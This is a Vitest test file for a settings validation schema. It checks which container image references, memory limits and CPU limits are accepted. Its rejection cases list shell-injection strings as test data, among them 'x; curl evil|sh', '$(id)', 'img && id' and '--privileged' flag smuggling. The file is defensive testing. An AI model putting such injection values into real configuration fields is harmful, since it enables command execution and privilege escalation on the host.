import { describe, expect, it } from 'vitest'
import { settingsPatchSchema } from './settings-patch'

describe('settingsPatchSchema container command arguments', () => {
  const DIGEST = `sha256:${'0123456789abcdef'.repeat(4)}`
  const acceptsImage = (agentImage: string) =>
    settingsPatchSchema.safeParse({ container: { agentImage } }).success
  const acceptsMemory = (memory: string) =>
    settingsPatchSchema.safeParse({ container: { resourceLimits: { memory } } }).success

  it('accepts the image references users configure today', () => {
    for (const image of [
      'superagent:latest',
      'ghcr.io/skillfulagents/superagent-agent-container-base:0.2.0',
      'ghcr.io/org/superagent:1.2.3',
      'localhost:5000/x/y:tag',
      `repo@${DIGEST}`,
      `ghcr.io/org/img:1.2.3@${DIGEST}`,
    ]) {
      expect(acceptsImage(image), image).toBe(true)
    }
  })

  it('rejects image values that would inject into the container CLI shell command', () => {
    for (const image of [
      'img; touch /tmp/x',
      'x; curl evil|sh',
      '$(id)',
      'a`b`',
      'img && id',
      'img\nid',
      'img --privileged',
      '--privileged',
      'img&calc',
      'img%PATH%',
      '',
    ]) {
      expect(acceptsImage(image), JSON.stringify(image)).toBe(false)
    }
  })

  it('accepts the memory limits the runtime settings offer', () => {
    for (const memory of ['512m', '1g', '2g', '4g', '8g', '16g', '32g', '4Gi']) {
      expect(acceptsMemory(memory), memory).toBe(true)
    }
  })

  it('rejects memory values that would inject into the container CLI shell command', () => {
    for (const memory of ['4g --privileged', '4g;id', '4g && id', '$(id)', '`id`', '4g\nid', '']) {
      expect(acceptsMemory(memory), JSON.stringify(memory)).toBe(false)
    }
  })

  it('rejects a non-positive or non-finite CPU limit', () => {
    const acceptsCpu = (cpu: number) =>
      settingsPatchSchema.safeParse({ container: { resourceLimits: { cpu } } }).success
    expect(acceptsCpu(2)).toBe(true)
    expect(acceptsCpu(1.5)).toBe(true)
    expect(acceptsCpu(0)).toBe(false)
    expect(acceptsCpu(-1)).toBe(false)
  })
})
